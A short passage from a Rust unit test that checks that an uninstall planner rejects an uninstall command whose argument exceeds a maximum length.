        let long = format!("\"C:\\Program Files\\A\\u.exe\" {}", "x".repeat(MAX_URL));
        assert!(plan_uninstall(&long, &roots(), MSI, &no_vars).is_err());
    }
}
